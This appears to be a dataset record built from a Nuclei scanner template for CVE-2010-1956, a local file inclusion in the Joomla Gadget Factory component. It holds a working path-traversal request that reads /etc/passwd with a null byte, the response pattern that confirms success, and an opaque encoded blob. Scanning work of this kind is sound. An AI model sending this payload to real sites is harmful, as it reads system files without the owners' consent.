# Slot: 972bef11dbcb5b8d
## Domain
security/nuclei/high

## Invariant
Joomla! Component Gadget Factory 1.0.0 - Local File Inclusion

## Context
tags: cve, cve2010, joomla, lfi, edb, thefactory, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-1956.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_gadgetfactory&controller=../../../../../../../../../../etc/passwd%00']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
7fEHASXqAwH69AUBCQYP/+4JBPYGARf59P/69wXKCf//Bg4A+/n6Bvf79QHv/wIJAvkY7/QA/vsUEPoKBxTMGQYH8O7yA/ECDxcNDAsE+Pz1/v4JBRoFGBEF9fIaAOwIAfjyf+T/APYBFPHrCQIFCP7pAOj/9gMDDgcN8Ab9ARUGF/MUAwUD/fIHDf/yAO/wAQruDPPt/RbwIQQA/A/2B//kBSXy0+4ZEwX8D/70BwcCL/gXAPr4DvTr9u7+B+n5+fkd/Pf5FNspEAES4AYA8//58v4RCdgI5w0X//QI75gF/gbt8PsE8QIVA+vo7wIU/vEP+vLrChH+MwL69A4lBukC9PEcDhYA/P3cDPD87wP6Aw3/ExP1/Qz4AhsE/vcJ/gb4IQD+HgPx+wb2A/sG/AIOCf0Q+/QUAgf58f8S76oBFgnx//jq9w0EAQD+AQ0JBRnuAxI/CuoH/vf6CvUDGwQM+v77//rwB+IJ/uP19QHqDwADBQcKD+76BQj6BRH1

## Metadata
- source: marked
- severity: high
